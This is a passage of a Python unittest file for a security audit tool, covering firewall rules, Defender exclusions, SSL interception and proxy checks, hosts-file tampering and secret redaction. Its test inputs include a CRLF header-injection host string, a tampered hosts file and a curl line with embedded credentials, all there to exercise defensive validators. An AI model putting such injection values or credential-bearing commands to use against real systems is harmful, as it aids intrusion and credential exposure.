            })
        sr_row = {r["element"]: r for r in srv_sum["rows"]}["System Restore"]
        self.assertEqual(sr_row["result"], "N/A")
        self.assertEqual(sr_row["reference"], "Windows Server")


class TestV251LiteParityUpgrades(unittest.TestCase):
    """Offline tests for all Tier 1, Tier 2, and Tier 3 v2.5.1 parity upgrades."""

    def test_tier1_utils_etw_dacl_gateway_remote_access(self):
        import secuditor._utils as utils
        from secuditor.gateway_discovery import GatewayDiscoveryAudit
        from secuditor.remote_access import RemoteAccessAudit
        from secuditor.shared_folders import SharedFoldersAudit
        from secuditor.traffic_flow import _EtwNetworkCapture

        # 1. _utils._system_exe fails closed for missing built-in .dll on Windows
        with (
            patch.object(utils, "_IS_WINDOWS", True),
            patch("os.path.isfile", return_value=False),
            patch("shutil.which", return_value=r"C:\Temp\wlanapi.dll"),
        ):
            with self.assertRaises(FileNotFoundError):
                utils._system_exe("wlanapi.dll")
            with self.assertRaises(FileNotFoundError):
                utils._system_exe("wtsapi32.dll")

        # 2. TrafficFlow ETW process() returns early without calling ProcessTrace when stopped
        from unittest.mock import MagicMock
        cap = _EtwNetworkCapture.__new__(_EtwNetworkCapture)
        cap._lock = __import__("threading").Lock()
        cap._stopped = True
        cap._trace_handle = 12345
        cap._advapi32 = MagicMock()
        cap.process()
        cap._advapi32.ProcessTrace.assert_not_called()

        # 3. GatewayDiscovery rejects invalid non-IP targets before probing sockets
        gw = GatewayDiscoveryAudit()
        with patch("socket.socket") as mock_sock, patch("urllib.request.urlopen") as mock_url:
            self.assertEqual(gw.detect_management_ports("not-an-ip"), "Unable to scan")
            self.assertEqual(gw.check_http_access("evil.example.com"), ("No web interface detected", ""))
            self.assertFalse(gw._check_http_redirect("not-an-ip"))
            mock_sock.assert_not_called()
            mock_url.assert_not_called()

        # 5. RemoteAccess tightened 1060 check
        rem = RemoteAccessAudit()
        rem.system = "Windows"
        with patch.object(rem, "_run_raw", return_value="[SC] OpenService FAILED 1060:\nThe specified service does not exist."):
            self.assertEqual(rem._windows_winrm_service()["status"], "Disabled")
        with patch.object(rem, "_run_raw", return_value="1060"):
            self.assertEqual(rem._windows_winrm_service()["status"], "Disabled")
        with patch.object(
            rem,
            "_run_raw",
            side_effect=[
                "SERVICE_NAME: WinRM\n        START_TYPE         : 2   AUTO_START\n        BINARY_PATH_NAME   : C:\\Path1060\\svchost.exe\n",
                "STATE              : 4  RUNNING\n",
            ],
        ):
            svc_info = rem._windows_winrm_service()
            self.assertEqual(svc_info["status"], "Enabled")
            self.assertTrue(svc_info["running"])

    def test_tier1_endpoint_firewall_defender_and_multiapp_macros(self):
        audit = SecurityAudit()
        audit.system = "Windows"

        # 1. Firewall weak rules: App=* / App=any treated as no-app, Public All Ports, rpc-epmap (port 135)
        entries = [
            ("RuleStar", "v2.31|Action=Allow|Active=TRUE|Dir=In|Profile=Private|Protocol=6|App=*|Name=Star AllPorts|"),
            ("RuleAny", "v2.31|Action=Allow|Active=TRUE|Dir=In|Profile=Private|Protocol=6|App=any|Name=Any AllPorts|"),
            ("RulePubAll", "v2.31|Action=Allow|Active=TRUE|Dir=In|Profile=Public|Protocol=6|App=C:\\Corp\\app.exe|Name=Pub App AllPorts|"),
            ("RuleRpc", "v2.31|Action=Allow|Active=TRUE|Dir=In|Profile=Public|Protocol=6|LPort=rpc-epmap|Name=RPC Map|"),
            ("RuleSafeScoped", "v2.31|Action=Allow|Active=TRUE|Dir=In|Profile=Private|Protocol=6|LPort=445|App=C:\\Corp\\app.exe|Name=Scoped Private|"),
        ]
        findings = audit._parse_firewall_rule_findings(entries, {"Public", "Private"})
        joined = " | ".join(f"{cat}: {desc}" for cat, desc in findings)
        self.assertIn("Star AllPorts", joined)
        self.assertIn("Any AllPorts", joined)
        self.assertIn("Pub App AllPorts", joined)
        self.assertIn("RPC Map", joined)
        self.assertIn("Port 135", joined)
        self.assertNotIn("Scoped Private", joined)

        # 2. Defender exclusions: %windir%, %programdata%, wildcard ext, wildcard proc
        fake_excl = {
            "Paths": [r"%windir%", r"%ProgramData%", r"C:\SafeApp\Data"],
            "Extensions": ["*", ".tmp", "*.*"],
            "Processes": ["*.exe", "safe.exe"],
        }

        class _FakeRegKey:
            def __init__(self, names):
                self._names = list(names)

            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

        def fake_open_key(hive, path, reserved=0, access=0):
            for sub in ("Paths", "Extensions", "Processes"):
                if path.endswith("\\" + sub):
                    return _FakeRegKey(fake_excl[sub])
            raise FileNotFoundError(path)

        def fake_enum_value(key, idx):
            if idx < len(key._names):
                return (key._names[idx], 0, 4)
            raise OSError("no more")

        import sys
        import types
        fake_winreg = types.SimpleNamespace(
            HKEY_LOCAL_MACHINE=1,
            KEY_READ=0x20019,
            KEY_WOW64_64KEY=0x0100,
            OpenKey=fake_open_key,
            EnumValue=fake_enum_value,
        )
        with patch.dict(sys.modules, {"winreg": fake_winreg}):
            ex_summary = audit._windows_defender_exclusions()
        self.assertTrue(ex_summary.startswith("High Risk"))
        self.assertIn("%ProgramData%", ex_summary)
        self.assertIn("%windir%", ex_summary)
        self.assertNotIn("SafeApp", ex_summary)

        # Also check wildcard extension & process individually
        for sub_key, bad_val in (("Extensions", "*.*"), ("Processes", "*.exe")):
            fake_excl["Paths"] = []
            fake_excl["Extensions"] = [bad_val] if sub_key == "Extensions" else []
            fake_excl["Processes"] = [bad_val] if sub_key == "Processes" else []
            with patch.dict(sys.modules, {"winreg": fake_winreg}):
                res_one = audit._windows_defender_exclusions()
            self.assertTrue(res_one.startswith("High Risk"), res_one)
            self.assertIn(bad_val, res_one)

        # 3. Multi-app Office macro policy reports weakest across Word/Excel/PowerPoint/Access
        reg_vals = {
            ("HKCU", r"Software\Microsoft\Office\16.0\Word\Security", "VBAWarnings"): 2,
            ("HKCU", r"Software\Microsoft\Office\16.0\Excel\Security", "VBAWarnings"): 1,
        }
        with patch(
            "secuditor.endpoint_security.read_registry_value",
            side_effect=lambda r, p, n: reg_vals.get((r, p, n)),
        ):
            macro_res = audit._windows_macro_policy()
        self.assertEqual(len(macro_res), 1)
        self.assertIn("Enabled (All macros allowed - Unsafe)", macro_res[0])
        self.assertIn("[Excel]", macro_res[0])

    def test_tier1_sensitive_paths_and_cmdline_redaction(self):
        import tempfile

        # 1. SensitivePaths WRITE_DAC & WRITE_OWNER bits
        self.assertNotEqual(SensitivePaths._ace_data_bits(0x00040000), 0)  # WRITE_DAC
        self.assertNotEqual(SensitivePaths._ace_data_bits(0x00080000), 0)  # WRITE_OWNER
        self.assertEqual(SensitivePaths._ace_data_bits(0x10000000), 0x000C0007)

        # 2. SensitivePaths _is_public_only_pem full-file streaming (>256 KB & boundary straddle) + 16 MB cap
        with tempfile.TemporaryDirectory() as tmpdir:
            cert_block = "-----BEGIN CERTIFICATE-----\n" + ("A" * 64 + "\n") * 20 + "-----END CERTIFICATE-----\n"
            # Construct a >300 KB PEM where PRIVATE KEY straddles the 256 KB boundary
            big_priv = os.path.join(tmpdir, "bundle_with_key.pem")
            filler_len = (256 * 1024) - 10
            pad_blocks = (filler_len // len(cert_block)) + 1
            prefix = (cert_block * pad_blocks)[:filler_len]
            with open(big_priv, "w", encoding="utf-8") as fh:
                fh.write(prefix + "-----BEGIN PRIVATE KEY-----\nMIIE...\n-----END PRIVATE KEY-----\n")
            self.assertFalse(SensitivePaths._is_public_only_pem(big_priv))

            big_pub = os.path.join(tmpdir, "bundle_public.pem")
            with open(big_pub, "w", encoding="utf-8") as fh:
                fh.write(cert_block * 220)
            self.assertTrue(SensitivePaths._is_public_only_pem(big_pub))

            # >16 MB fails closed
            with patch("os.path.getsize", return_value=(17 * 1024 * 1024)):
                self.assertFalse(SensitivePaths._is_public_only_pem(big_pub))

        # 3. SuspiciousProcesses cmdline secret redaction (URL creds, @ in password, bare -p untouched)
        cmd = (
            "curl -u bob:p@ss123 -H \"Authorization: Bearer tok_abc999\" "
            "https://alice:s3cr@t@corp.example.com/api --password myp@ssword "
            "API_KEY=xyz789 ssh -p 2222 ops@host"
        )
        red = SuspiciousProcesses._format_cmdline_preview(cmd, max_len=400)
        self.assertNotIn("p@ss123", red)
        self.assertNotIn("tok_abc999", red)
        self.assertNotIn("s3cr@t", red)
        self.assertNotIn("myp@ssword", red)
        self.assertNotIn("xyz789", red)
        self.assertIn("https://alice:[REDACTED]@corp.example.com/api", red)
        self.assertIn("ssh -p 2222", red)

    def test_tier1_ssl_interception_upgrades(self):
        from cryptography import x509
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import rsa
        from cryptography.x509.oid import NameOID
        import struct

        audit = SSLInterception()

        # 1. _parse_proxy_host_port precedence & defaults
        self.assertEqual(
            SSLInterception._parse_proxy_host_port("proxy.corp:8443;http=other:80"),
            ("proxy.corp", 8443),
        )
        self.assertEqual(
            SSLInterception._parse_proxy_host_port("https://secure.corp"),
            ("secure.corp", 443),
        )
        self.assertEqual(
            SSLInterception._parse_proxy_host_port("http://plain.corp"),
            ("plain.corp", 8080),
        )
        self.assertIsNone(SSLInterception._parse_proxy_host_port("http://bad.corp:99999"))

        # 2. _open_tls_socket rejects whitespace / CRLF in host
        with self.assertRaises(ValueError):
            audit._open_tls_socket("evil.com\r\nHost: x", 443)

        # 3. _extract_der_from_reg_blob extracts prop_id=32 DER certificate
        der_sample = TestSSLInterceptionAudit._build_test_der("DO_NOT_TRUST_FiddlerRoot", "DO_NOT_TRUST_FiddlerRoot")
        tlv_blob = struct.pack("<III", 32, 1, len(der_sample)) + der_sample
        self.assertEqual(SSLInterception._extract_der_from_reg_blob(tlv_blob), der_sample)

        # 4. ssl.SSLError on configured proxy returns Suspicious (no fallback to Direct)
        with (
            patch.object(audit, "_audit_hkcu_root_store", return_value=([], [], set())),
            patch.object(audit, "_get_configured_https_proxy", return_value=(("127.0.0.1", 8080), False)),
            patch.object(audit, "_fetch_peer_cert", side_effect=ssl.SSLError("WRONG_VERSION_NUMBER")),
        ):
            err_res = audit.audit("www.google.com", 443)
        self.assertEqual(err_res["verdict"], "Suspicious")
        self.assertTrue(err_res["ssl_interception_detected"])
        self.assertIn("TLS handshake failed", err_res["interception_reason"])

        # 5. HKCU MITM root escalates even a clean TLS probe to Suspicious
        clean_der = TestSSLInterceptionAudit._build_test_der("Google Trust Services", "*.google.com")
        fiddler_root = {"label": "DO_NOT_TRUST_FiddlerRoot"}
        with (
            patch("platform.system", return_value="Windows"),
            patch.object(
                audit,
                "_audit_hkcu_root_store",
                return_value=([fiddler_root], [fiddler_root], {"do_not_trust_fiddlerroot"}),
            ),
            patch.object(audit, "_get_configured_https_proxy", return_value=(None, False)),
            patch.object(audit, "_fetch_peer_cert", return_value=(clean_der, "TLSv1.3", "TLS_AES_256_GCM_SHA384", "142.250.1.1")),
            patch.object(audit, "_verify_public_chain", return_value=True),
        ):
            hkcu_res = audit.audit("www.google.com", 443)
        self.assertEqual(hkcu_res["verdict"], "Suspicious")
        self.assertTrue(hkcu_res["ssl_interception_detected"])
        self.assertIn("HKCU store", hkcu_res["interception_reason"])
        self.assertIn("DO_NOT_TRUST_FiddlerRoot", hkcu_res["interception_reason"])

        # 6. Issuer in HKCU blocks Likely Legitimate downgrade even for known vendor name
        z_der = TestSSLInterceptionAudit._build_test_der("Zscaler", "www.google.com")
        with (
            patch("platform.system", return_value="Windows"),
            patch.object(
                audit,
                "_audit_hkcu_root_store",
                return_value=([{"label": "Zscaler"}], [], {"zscaler"}),
            ),
            patch.object(audit, "_get_configured_https_proxy", return_value=(None, False)),
            patch.object(audit, "_fetch_peer_cert", return_value=(z_der, "TLSv1.3", "TLS_AES_256_GCM_SHA384", "10.0.0.1")),
            patch.object(audit, "_verify_public_chain", return_value=False),
        ):
            z_res = audit.audit("www.google.com", 443)
        self.assertEqual(z_res["verdict"], "Suspicious")
        self.assertFalse(z_res["interception_legit"])

        # 7. Weak TLS / weak cipher / >398d / self-signed / weak RSA-1024 cert flags Suspicious
        weak_key = rsa.generate_private_key(public_exponent=65537, key_size=1024)
        now = datetime.now(timezone.utc)
        name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "selfsigned.local")])
        weak_der = (
            x509.CertificateBuilder()
            .subject_name(name)
            .issuer_name(name)
            .public_key(weak_key.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(now - timedelta(days=1))
            .not_valid_after(now + timedelta(days=500))
            .sign(weak_key, hashes.SHA256())
            .public_bytes(serialization.Encoding.DER)
        )
        with (
            patch.object(audit, "_audit_hkcu_root_store", return_value=([], [], set())),
            patch.object(audit, "_get_configured_https_proxy", return_value=(None, False)),
            patch.object(audit, "_fetch_peer_cert", return_value=(weak_der, "TLSv1.1", "RC4-SHA", "10.0.0.5")),
            patch.object(audit, "_verify_public_chain", return_value=True),
        ):
            weak_res = audit.audit("www.google.com", 443)
        self.assertEqual(weak_res["verdict"], "Suspicious")
        self.assertIn("Self-signed", weak_res["interception_reason"])
        self.assertIn("TLSv1.1", weak_res["interception_reason"])
        self.assertIn("RC4-SHA", weak_res["interception_reason"])
        self.assertIn("1024-bit", weak_res["interception_reason"])

        # 8. Multi-host default audit probes all 3 default hosts
        probed_hosts = []

        def fake_probe(host, port, **kwargs):
            probed_hosts.append(host)
            return {
                "target": f"{host}:{port}",
                "verdict": "Not Detected",
                "ssl_interception_detected": False,
                "interception_legit": False,
                "interception_reason": "Valid certificate signed by trusted public CA",
                "issuer": "DigiCert",
                "subject": host,
                "valid_from": "2026-01-01 00:00:00 UTC",
                "valid_to": "2026-12-01 00:00:00 UTC",
                "key_type": "ECC",
                "key_bits": 256,
                "tls_version": "TLSv1.3",
                "cipher_suite": "TLS_AES_256_GCM_SHA384",
                "fingerprint_sha256": "AA:BB",
                "via_proxy": False,
            }

        with (
            patch.object(audit, "_audit_hkcu_root_store", return_value=([], [], set())),
            patch.object(audit, "_get_configured_https_proxy", return_value=(None, False)),
            patch.object(audit, "_probe_single_host", side_effect=fake_probe),
        ):
            multi_res = audit.audit()
        self.assertEqual(probed_hosts, ["www.google.com", "www.microsoft.com"])
        self.assertEqual(multi_res["verdict"], "Not Detected")

    def test_tier1_suspicious_proxy_upgrades(self):
        import psutil
        from collections import namedtuple

        audit = SuspiciousProxy()
        audit.system = "Windows"

        # 1. Authority-scoped _sanitize_proxy_value preserves PAC paths containing '@'
        sanitized_creds, had_creds = SuspiciousProxy._sanitize_proxy_value(
            "http://alice:p@ssword@proxy.corp:8080/path"
        )
        self.assertTrue(had_creds)
        self.assertEqual(sanitized_creds, "http://alice:***@proxy.corp:8080/path")

        sanitized_pac, pac_had_creds = SuspiciousProxy._sanitize_proxy_value(
            "http://proxy.corp:8080/pac/@corp/proxy.pac"
        )
        self.assertFalse(pac_had_creds)
        self.assertEqual(sanitized_pac, "http://proxy.corp:8080/pac/@corp/proxy.pac")

        # 2. WPAD byte-8 bit 0x08 detection
        blob_on = bytes([0x46, 0, 0, 0, 1, 0, 0, 0, 0x09, 0, 0, 0])
        blob_off = bytes([0x46, 0, 0, 0, 1, 0, 0, 0, 0x01, 0, 0, 0])
        with patch("secuditor.suspicious_proxy.read_registry_value", return_value=blob_on):
            self.assertTrue(SuspiciousProxy._read_wpad_flag_from_blob("HKCU", r"Software\Internet Settings"))
        with patch("secuditor.suspicious_proxy.read_registry_value", return_value=blob_off):
            self.assertFalse(SuspiciousProxy._read_wpad_flag_from_blob("HKCU", r"Software\Internet Settings"))

        # 3. _find_listener_for_port marks SYSTEM AccessDenied as access_denied (not unowned high-risk)
        Addr = namedtuple("Addr", ["ip", "port"])
        Conn = namedtuple("Conn", ["status", "laddr", "pid"])
        fake_conn = Conn(psutil.CONN_LISTEN, Addr("127.0.0.1", 9000), 444)

        class _DeniedProc:
            def __init__(self, pid):
                pass
            def name(self):
                raise psutil.AccessDenied(pid=444)

        with (
            patch("psutil.net_connections", return_value=[fake_conn]),
            patch("psutil.Process", side_effect=_DeniedProc),
        ):
            info = audit._find_listener_for_port(9000, "127.0.0.1")
        self.assertTrue(info["access_denied"])

        # 4. _scan_unregistered_proxy_listeners: detects bore/Tor; Linux port 1080 'Not Applicable' not false-flagged
        lin_audit = SuspiciousProxy()
        lin_audit.system = "Linux"
        fake_conns = [
            Conn(psutil.CONN_LISTEN, Addr("127.0.0.1", 1080), 101),
            Conn(psutil.CONN_LISTEN, Addr("127.0.0.1", 7899), 102),
        ]

        class _FakeProc:
            def __init__(self, pid):
                self._pid = pid
            def name(self):
                return "ssh" if self._pid == 101 else "bore"
            def exe(self):
                return "/usr/bin/ssh" if self._pid == 101 else "/tmp/bore"

        with (
            patch("psutil.net_connections", return_value=fake_conns),
            patch("psutil.Process", side_effect=_FakeProc),
        ):
            unreg = lin_audit._scan_unregistered_proxy_listeners(set(), ("/tmp/",))
        names = [u["name"] for u in unreg]
        self.assertIn("bore", names)
        self.assertNotIn("ssh", names)

        # 5. Plaintext proxy credentials trigger Suspicious & all loopback listeners must be legitimate
        fake_legit_listener = {
            "pid": 111, "name": "zsatunnel.exe", "path": r"C:\Program Files\Zscaler\zsatunnel.exe",
            "signature": "Valid", "signer": "Zscaler, Inc.", "access_denied": False,
        }
        fake_bad_listener = {
            "pid": 222, "name": "rogue.exe", "path": r"C:\Program Files\Rogue\rogue.exe",
            "signature": "NotSigned", "signer": "", "access_denied": False,
        }
        with (
            patch.object(
                audit,
                "_collect_wininet",
                return_value={
                    "manual": "http=http://user:secret@127.0.0.1:9000;https=127.0.0.1:9001",
                    "raw_manual": "http=http://user:secret@127.0.0.1:9000;https=127.0.0.1:9001",
                    "pac": None,
                    "autodetect": False,
                    "policy_enforced": False,
                    "override": "<local>",
                },
            ),
            patch.object(audit, "_collect_winhttp", return_value=("Direct Access", "")),
            patch.object(audit, "_collect_env_proxies", return_value=([], [])),
            patch.object(audit, "_collect_portproxy_rules", return_value=[]),
            patch.object(audit, "_scan_unregistered_proxy_listeners", return_value=[]),
            patch.object(
                audit,
                "_find_listener_for_port",
                side_effect=lambda port, host=None: fake_legit_listener if port == 9000 else fake_bad_listener,
            ),
        ):
            rep = audit.audit()
        self.assertEqual(rep["analysis"]["verdict"], "Suspicious")
        self.assertNotIn("secret", rep["configuration"]["system_manual"])
        self.assertIn("***", rep["configuration"]["system_manual"])
        self.assertEqual(rep["configuration"]["bypass_list"], "<local>")
        self.assertTrue(any("credentials" in t.lower() for t in rep["analysis"]["triggers"]))

    def test_tier2_cloud_password_policy_and_cli_labels(self):
        from secuditor.cli import _format_label
        from secuditor.summary_report import build_summary_report

        # 1. Cloud-backed Windows account with Hello + Lockout -> Strong / Pass
        s1 = build_summary_report({
            "password_policy": {
                "platform": "Windows",
                "account_type": "cloud",
                "settings": {
                    "minimum_length": {"status": "unknown", "value": None},
                    "lockout_threshold": {"status": "detected", "value": 5},
                    "pin_or_biometrics": {"status": "detected", "value": "Enabled"},
                },
            }
        })
        row1 = {r["element"]: r for r in s1["rows"]}["Password Policy"]
        self.assertEqual(row1["status"], "Strong")
        self.assertEqual(row1["result"], "Pass")

        # 2. Cloud-backed Windows account with Hello only -> Moderate / Pass
        s2 = build_summary_report({
            "password_policy": {
                "platform": "Windows",
                "account_type": "cloud",
                "settings": {
                    "minimum_length": {"status": "unknown", "value": None},
                    "lockout_threshold": {"status": "detected", "value": 0},
                    "pin_or_biometrics": {"status": "detected", "value": "Enabled"},
                },
            }
        })
        row2 = {r["element"]: r for r in s2["rows"]}["Password Policy"]
        self.assertEqual(row2["status"], "Moderate")
        self.assertEqual(row2["result"], "Pass")

        # 3. CLI acronym formatting for HKCU / MITM / CAs
        self.assertEqual(_format_label("hkcu_root_cas"), "HKCU Root CAs")
        self.assertEqual(_format_label("hkcu_mitm_root_cas"), "HKCU MITM Root CAs")

    def test_v132_summary_ssl_error_and_proxy_edge_cases(self):
        from secuditor.summary_report import build_summary_report

        # 1. SummaryReport retains SSL/TLS Interception row when Suspicious/Unknown also carries "error"
        s_susp = build_summary_report({
            "ssl_interception": {
                "verdict": "Suspicious",
                "ssl_interception_detected": True,
                "error": "TLS handshake failed through proxy",
            }
        })
        ssl_row = {r["element"]: r for r in s_susp["rows"]}["SSL/TLS Interception"]
        self.assertEqual(ssl_row["status"], "Detected")
        self.assertEqual(ssl_row["result"], "Fail")
        self.assertIn("T1557", ssl_row["mitre"])

        s_unk = build_summary_report({
            "ssl_interception": {
                "verdict": "Unknown",
                "error": "Direct TLS blocked (PAC proxy configured)",
            }
        })
        ssl_unk = {r["element"]: r for r in s_unk["rows"]}["SSL/TLS Interception"]
        self.assertEqual(ssl_unk["status"], "Unknown")
        self.assertEqual(ssl_unk["result"], "N/A")

        # Pure crash dict without verdict is still omitted cleanly
        s_err = build_summary_report({"ssl_interception": {"error": "RuntimeError"}})
        self.assertNotIn("SSL/TLS Interception", {r["element"] for r in s_err["rows"]})

        # 2. Schemeless proxy credential containing '=' does not leak password prefix
        san, had_c = SuspiciousProxy._sanitize_proxy_value("alice:sec=ret@proxy.corp:8080")
        self.assertTrue(had_c)
        self.assertEqual(san, "alice:***@proxy.corp:8080")
        self.assertNotIn("sec=", san)

        # 3. _collect_env_proxies preserves distinct lowercase & uppercase POSIX proxy vars
        lin_prx = SuspiciousProxy()
        lin_prx.system = "Linux"
        fake_env = {
            "HTTP_PROXY": "http://upper.corp:8080",
            "http_proxy": "http://lower.corp:3128",
            "NO_PROXY": "localhost",
            "no_proxy": "127.0.0.1",
        }
        with patch.object(os, "environ", fake_env), patch("builtins.open", side_effect=OSError):
            entries, no_proxies = lin_prx._collect_env_proxies()
        vals = [v for _, _, v in entries]
        self.assertIn("http://upper.corp:8080", vals)
        self.assertIn("http://lower.corp:3128", vals)
        self.assertIn("localhost", no_proxies)
        self.assertIn("127.0.0.1", no_proxies)

        # 4. Non-root macOS restricted loopback listener returns Unknown (not Likely Legitimate)
        mac_prx = SuspiciousProxy()
        mac_prx.system = "Darwin"
        with (
            patch.object(
                mac_prx,
                "_collect_macos_system_proxy",
                return_value={
                    "manual": "http=127.0.0.1:8080",
                    "raw_manual": "http=127.0.0.1:8080",
                    "pac": None,
                    "autodetect": False,
                    "policy_enforced": False,
                },
            ),
            patch.object(mac_prx, "_collect_env_proxies", return_value=([], [])),
            patch.object(mac_prx, "_scan_unregistered_proxy_listeners", return_value=[]),
            patch.object(
                mac_prx,
                "_find_listener_for_port",
                return_value={
                    "pid": None,
                    "name": "Restricted (Permission Denied)",
                    "path": "",
                    "signature": "Unknown",
                    "signer": "",
                    "restricted": True,
                },
            ),
        ):
            mac_rep = mac_prx.audit()
        self.assertEqual(mac_rep["analysis"]["verdict"], "Unknown")

        # 5. Mixed loopback endpoints (one Zscaler-signed + one unowned) must stay Suspicious
        win_prx = SuspiciousProxy()
        win_prx.system = "Windows"
        z_listener = {
            "pid": 111,
            "name": "zsatunnel.exe",
            "path": r"C:\Program Files\Zscaler\zsatunnel.exe",
            "signature": "Valid",
            "signer": "Zscaler, Inc.",
            "access_denied": False,
        }
        with (
            patch.object(
                win_prx,
                "_collect_wininet",
                return_value={
                    "manual": "http=127.0.0.1:9000;https=127.0.0.1:9999",
                    "raw_manual": "http=127.0.0.1:9000;https=127.0.0.1:9999",
                    "pac": None,
                    "autodetect": False,
                    "policy_enforced": False,
                },
            ),
            patch.object(win_prx, "_collect_winhttp", return_value=("Direct Access", "")),
            patch.object(win_prx, "_collect_env_proxies", return_value=([], [])),
            patch.object(win_prx, "_collect_portproxy_rules", return_value=[]),
            patch.object(win_prx, "_scan_unregistered_proxy_listeners", return_value=[]),
            patch.object(
                win_prx,
                "_find_listener_for_port",
                side_effect=lambda port, host=None: z_listener if port == 9000 else None,
            ),
        ):
            mix_rep = win_prx.audit()
        self.assertEqual(mix_rep["analysis"]["verdict"], "Suspicious")
        self.assertFalse(mix_rep["analysis"]["proxy_legit"])

    def test_v134_linux_kali_bug_fixes(self):
        import sys
        import tempfile

        from secuditor.domain_settings import DomainSettingsAudit
        from secuditor.endpoint_security import SecuritySettingsAudit
        from secuditor.html_report import _SUMMARY_SECTION_MAP
        from secuditor.network_settings import NetworkSettingsAudit
        from secuditor.sensitive_paths import SensitivePathsAudit
        from secuditor.shared_folders import SharedFoldersAudit
        from secuditor.summary_report import build_summary_report

        # 1. DomainSettings: winbind in nsswitch.conf without active winbindd pipe stays None
        nss_winbind = "passwd: files systemd winbind\ngroup: files systemd winbind\n"
        with (
            patch("builtins.open", return_value=io.StringIO(nss_winbind)),
            patch("os.path.exists", return_value=False),
        ):
            self.assertIsNone(DomainSettingsAudit._linux_nsswitch_directory())
        with (
            patch("builtins.open", return_value=io.StringIO(nss_winbind)),
            patch("os.path.exists", side_effect=lambda p: p == "/run/samba/winbindd/pipe"),
        ):
            self.assertEqual(DomainSettingsAudit._linux_nsswitch_directory(), "Winbind")

        # 2. NetworkSettings: standard Debian/Kali IPv6 multicast entries are Clean; tampered ones caught
        net_audit = NetworkSettingsAudit()
        net_audit.system = "Linux"
        kali_hosts = (
            "127.0.0.1\tlocalhost\n"
            "127.0.1.1\tkalitest\n"
            "::1\tlocalhost ip6-localhost ip6-loopback\n"
            "ff02::1\tip6-allnodes\n"
            "ff02::2\tip6-allrouters\n"
        )
        with (
            patch("os.path.isfile", return_value=True),
            patch("os.path.getsize", return_value=len(kali_hosts)),
            patch("builtins.open", return_value=io.StringIO(kali_hosts)),
            patch("socket.gethostname", return_value="kalitest"),
        ):
            self.assertEqual(
                net_audit._inspect_hosts_file(),
                ["Clean (default entries only)"],
            )

        tampered_hosts = "ff02::1 evil.example\n203.0.113.5 ip6-allnodes\n"
        with (
            patch("os.path.isfile", return_value=True),
            patch("os.path.getsize", return_value=len(tampered_hosts)),
            patch("builtins.open", return_value=io.StringIO(tampered_hosts)),
            patch("socket.gethostname", return_value="kalitest"),
        ):
            tampered_res = net_audit._inspect_hosts_file()
            self.assertTrue(any("evil.example" in ln for ln in tampered_res))
            self.assertTrue(any("203.0.113.5 -> ip6-allnodes" in ln for ln in tampered_res))

        # 3. SharedFolders: inactive Samba does not report default smb.conf [homes]
        smb_audit = SharedFoldersAudit()
        smb_audit.system = "Linux"
        default_smb = "[global]\nworkgroup = WORKGROUP\n[homes]\ncomment = Home Directories\nvalid users = %S\n"
        real_open = builtins.open

        def fake_smb_open(path, *args, **kwargs):
            if path == "/etc/samba/smb.conf":
                return io.StringIO(default_smb)
            if path == "/etc/exports":
                raise FileNotFoundError(path)
            return real_open(path, *args, **kwargs)

        with (
            patch.object(smb_audit, "_linux_samba_active", return_value=False),
            patch("builtins.open", side_effect=fake_smb_open),
        ):
            smb_rep = smb_audit.audit()
        self.assertEqual(smb_rep["count"], 0)
        self.assertEqual(smb_rep["shares"], [])

        # 4. SensitivePaths: Linux system targets scan directories with pattern filters (no index.html / .flag FP)
        self.assertIn("/var/www/html", SensitivePathsAudit._LINUX_SYSTEM_TARGETS)
        self.assertIn("/var/lib/mysql", SensitivePathsAudit._LINUX_SYSTEM_TARGETS)
        self.assertNotIn("/var/www/html/*", SensitivePathsAudit._LINUX_SYSTEM_TARGETS)
        self.assertNotIn("/var/lib/mysql/*", SensitivePathsAudit._LINUX_SYSTEM_TARGETS)
        with tempfile.TemporaryDirectory() as td:
            www_dir = os.path.join(td, "var", "www", "html")
            mysql_dir = os.path.join(td, "var", "lib", "mysql")
            os.makedirs(www_dir)
            os.makedirs(mysql_dir)
            for fname in ("index.html", "index.nginx-debian.html", ".env"):
                with open(os.path.join(www_dir, fname), "w", encoding="utf-8") as fh:
                    fh.write("demo")
            for fname in ("debian-11.8.flag", "mariadb_upgrade_info", "ibdata1", "dump.sql"):
                with open(os.path.join(mysql_dir, fname), "w", encoding="utf-8") as fh:
                    fh.write("demo")

            sp = SensitivePathsAudit()
            sp.system = "Linux"
            with patch.object(sp, "inspect_acl", return_value=("exposed", "Exposed: World-readable (0o644)")):
                www_hits = {os.path.basename(x["target"]) for x in sp._scan_target_directory(www_dir)}
                mysql_hits = {os.path.basename(x["target"]) for x in sp._scan_target_directory(mysql_dir)}
            self.assertEqual(www_hits, {".env"})
            self.assertEqual(mysql_hits, {"dump.sql"})

        # 5. EndpointSecurity: Linux Auto Screen Lock is desktop-aware (XFCE != GNOME)
        ep = SecuritySettingsAudit()
        ep.system = "Linux"
        with (
            patch.dict(os.environ, {"XDG_CURRENT_DESKTOP": "XFCE", "DESKTOP_SESSION": "lightdm-xsession"}, clear=False),
            patch("shutil.which", side_effect=lambda c: f"/usr/bin/{c}" if c in ("gsettings", "xfconf-query") else None),
            patch.object(ep, "_run", side_effect=lambda cmd: "false" if cmd[0] == "xfconf-query" and cmd[-1] == "/lock/enabled" else "true"),
        ):
            self.assertEqual(
                ep._linux_auto_screen_lock({"xfce4-session", "xfce4-screensaver"}),
                "Disabled (XFCE screensaver lock)",
            )
        with (
            patch.dict(os.environ, {"XDG_CURRENT_DESKTOP": "", "DESKTOP_SESSION": ""}, clear=False),
            patch("shutil.which", return_value="/usr/bin/gsettings"),
            patch.object(ep, "_run", return_value="true"),
        ):
            self.assertEqual(ep._linux_auto_screen_lock(set()), "Unknown")
        with (
            patch.dict(os.environ, {"XDG_CURRENT_DESKTOP": "GNOME", "DESKTOP_SESSION": "gnome"}, clear=False),
            patch("shutil.which", return_value="/usr/bin/gsettings"),
            patch.object(ep, "_run", return_value="true"),
        ):
            self.assertEqual(
                ep._linux_auto_screen_lock({"gnome-shell"}),
                "Enabled (GNOME screensaver lock)",
            )

        # 6. SummaryReport: Linux AppArmor is not double-counted as Endpoint Protection & Elevation Prompt
        lin_sum = build_summary_report({
            "endpoint_security": {
                "platform": "Linux",
                "hostname": "kalitest",
                "checks": {
                    "Mandatory Access Control": "AppArmor (Enabled)",
                    "Endpoint Protection": [],
                    "Host-based Firewall": "nftables (Off)",
                },
            }
